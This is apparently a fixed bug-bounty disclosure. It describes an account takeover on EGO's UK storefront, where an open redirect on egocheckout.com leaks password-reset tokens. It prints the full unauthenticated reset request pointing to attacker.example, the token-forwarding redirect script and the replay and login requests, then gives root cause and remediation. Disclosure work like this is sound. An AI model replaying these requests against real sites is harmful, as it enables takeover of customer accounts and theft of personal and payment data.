---
title: "EGO: Account Takeover via Password-Reset Token Leak Through an Open RedirectUrl"
date: 2026-12-08 00:00:00 +0000
categories: [Web, AccountTakeover]
tags: [bugbounty, account-takeover, idor, open-redirect, fixed]
---
 
## Target
 
EGO Power+ is an outdoor power equipment brand, lawn mowers, chainsaws, leaf
blowers, hedge trimmers and similar cordless tools, owned by Chervon, a
Chinese power-tool manufacturer founded in Nanjing in 1994. EGO itself
launched in 2014 and became the top-rated brand in battery-powered outdoor
power equipment. The brand is sold across North America, Europe and
Australia, with its outdoor tools built around the company's own battery and
charger ecosystem.
 
`ego.co.uk` is EGO's UK e-commerce storefront, and `egocheckout.com` is a
separate domain it uses as part of the checkout/account flow, the one that
ends up relaying the password-reset token in this report.

![texto alternativo](/assets/img/posts/Screenshot%202026-12-08%20001727.png)

## Summary
 
The password-reset flow accepts a client-supplied `redirectUrl` and embeds it
in the legitimate reset email. The link in that email points to
`egocheckout.com`, which runs a small redirect script that forwards **every
remaining query parameter, including the customer ID and the reset token**
to whatever `redirectTo` the attacker originally supplied.
 
That means an attacker only needs the victim's email address to:
 
1. Trigger a password-reset request with `redirectUrl` pointed at infrastructure they control.
2. Wait for the victim to click the legitimate-looking reset link from the real EGO sender.
3. Receive the victim's `customerId` and reset token as query parameters on their own domain.
4. Replay those two values against the reset-password endpoint.
5. Log in as the victim with a password of their choosing.
 
Reproduced end-to-end on a disposable test account.
 
## Step-by-step
 
### Step 1: Request a reset with an attacker-controlled `redirectUrl`
 
**Endpoint:** `POST https://ego.co.uk/api/commerce/custom/requestPasswordReset`
**Auth:** none
 
```http
POST /api/commerce/custom/requestPasswordReset HTTP/2
Host: ego.co.uk
Cookie: <session/tracking cookies omitted>
Requested-Url: https://ego.co.uk/reset-password
X-Alokai-Locale: uk
Accept: application/json
Content-Type: application/json
Origin: https://ego.co.uk
Referer: https://ego.co.uk/reset-password
 
[{"email":"<victim-email>","redirectUrl":"https://attacker.example/confirm-reset-password"}]
```

**Response:**
 
```http
HTTP/1.1 200 OK
Content-Type: application/json
 
{"data":{"customer":{"requestResetPassword":{"errors":[]}}}}
```
 

![texto alternativo](/assets/img/posts/Screenshot%202026-12-08%20002242.png)

![texto alternativo](/assets/img/posts/Screenshot%202026-12-08%20002501.png)

Note the body is sent as a JSON array with a single object, consistent with
the backend being a batched/GraphQL-style commerce API (Alokai). No
authentication is required to trigger this for any known email address, and
nothing about the request ties it to the attacker's own identity.
 
### Step 2: The legitimate email carries the token
 
The email body contains a link of this shape:
 
```text
https://egocheckout.com?redirectTo=https://attacker.example/confirm-reset-password&c=<customerId>&t=<resetToken>
```

![texto alternativo](assets/img/posts/IMG_2099.png)
 
- `c`: the victim's `customerId`.
- `t`: the one-time reset token.
- `redirectTo`: the value the attacker supplied in Step 1.
 
Everything in this email is legitimate: real sender domain, real token, sent
by EGO's own system. Nothing here looks like phishing.
 
### Step 3: `egocheckout.com`'s redirect forwards `c` and `t` to the attacker
 
When the victim (or their mail client's link-prefetcher) opens that URL,
`egocheckout.com` serves a small client-side script that does this:
 
```js
const getUrlParameters = (name) => {
  const params = {};
  const queryString = window.location.search.substring(1);
  const regex = /([^&=]+)=([^&]*)/g;
  let match;
  while (match = regex.exec(queryString)) {
    params[decodeURIComponent(match[1])] = decodeURIComponent(match[2]);
  }
  return params;
};
 
const buildQueryString = (params) => {
  return Object.keys(params)
    .map(key => encodeURIComponent(key) + '=' + encodeURIComponent(params[key]))
    .join('&');
};
 
const handleRedirection = () => {
  const params = getUrlParameters();
  let redirectTo = params['redirectTo'];
  if (redirectTo) {
    delete params['redirectTo'];
    const queryParams = buildQueryString(params);   // keeps c and t
    if (!/^https?:\/\//i.test(redirectTo)) {
      redirectTo = 'https://' + redirectTo;
    }
    const newUrl = redirectTo + (queryParams ? '?' + queryParams : '');
    window.location.href = newUrl;
  }
};
 
handleRedirection();
window.addEventListener('popstate', handleRedirection);
window.addEventListener('hashchange', handleRedirection);
```
 
It strips `redirectTo` out, but reattaches every *other* query parameter,
`c` and `t` included, to the destination before redirecting. The browser
lands on:
 
```text
https://attacker.example/confirm-reset-password?c=<customerId>&t=<resetToken>
```


![texto alternativo](/assets/img/posts/Screenshot%202026-12-07%20140518.png)

at which point the attacker's server has both values in its access logs.
 
### Step 4: Replay the leaked token
 
**Endpoint:** `POST https://ego.co.uk/api/commerce/custom/resetPassword`
**Auth:** none: only `customerId` + token are required
 
```http
POST /api/commerce/custom/resetPassword HTTP/1.1
Host: ego.co.uk
Content-Type: application/json
Origin: https://ego.co.uk
Referer: https://ego.co.uk/confirm-reset-password
 
{
  "customerId": "<customerId>",
  "token": "<resetToken>",
  "newPassword": "<attacker-chosen-password>"
}
```
 
```http
HTTP/1.1 200 OK
Content-Type: application/json
 
{"data":{"customer":{"resetPassword":{"errors":[]}}}}
```
 
### Step 5: Log in as the victim
 
**Endpoint:** `POST https://ego.co.uk/api/commerce/unified/loginCustomer`
 
```http
POST /api/commerce/unified/loginCustomer HTTP/1.1
Host: ego.co.uk
Content-Type: application/json
Origin: https://ego.co.uk
 
{"email":"<victim-email>","password":"<attacker-chosen-password>"}
```
 
```http
HTTP/1.1 200 OK
Content-Type: application/json
 
{"customer":{"email":"<victim-email>","firstName":"...","id":"<customerId>","lastName":"..."}}
```
 
### Step 6: Confirm full account access
 
```http
GET /api/commerce/custom/getCustomer HTTP/1.1
Host: ego.co.uk
Cookie: <attacker session>
```
 
returns the victim's full profile: name, email, addresses, customer group
and store-credit balance: confirming the takeover is complete.
 
## Impact
 
- **Full account takeover** of any customer who opens the reset email, the
  attacker sets the password, not the victim.
- Access to PII (name, email, addresses), order history, saved payment
  methods, store credit and gift cards.
- The vector is highly credible: the sender is real, the token is real, and
  the redirect domain (`egocheckout.com`) belongs to the target. Nothing in
  the chain looks like phishing to the victim.
- Because many clients prefetch links in emails, the leak can happen without
  any deliberate click from the victim.
- Since `requestPasswordReset` requires no authentication, this can be
  triggered at scale against any known email address.
 
## Root cause
 
1. `requestPasswordReset` trusts a client-supplied `redirectUrl` and embeds it
   directly into the password-reset email.
2. `egocheckout.com` has an open redirect that forwards **all** query
   parameters, including sensitive ones like `c` and `t`, to an arbitrary,
   attacker-chosen destination.
 
## Remediation
 
- Stop accepting `redirectUrl` from the client. Use a fixed, server-defined
  path, or validate against a strict allowlist of origin + path.
- Fix the open redirect on `egocheckout.com`: never forward arbitrary query
  parameters to a `redirectTo` destination, and allowlist permitted hosts.
- Make reset tokens single-use, short-lived, and bound to the session, user
  agent, or IP that requested them.
- Add rate limiting and anomaly alerts on `requestPasswordReset`.
- Invalidate existing sessions and tokens after a successful reset, and
  notify the account owner by email.
- Audit other flows that accept a `redirectTo`/`redirectUrl` parameter
  (login, email verification, checkout) for the same pattern.
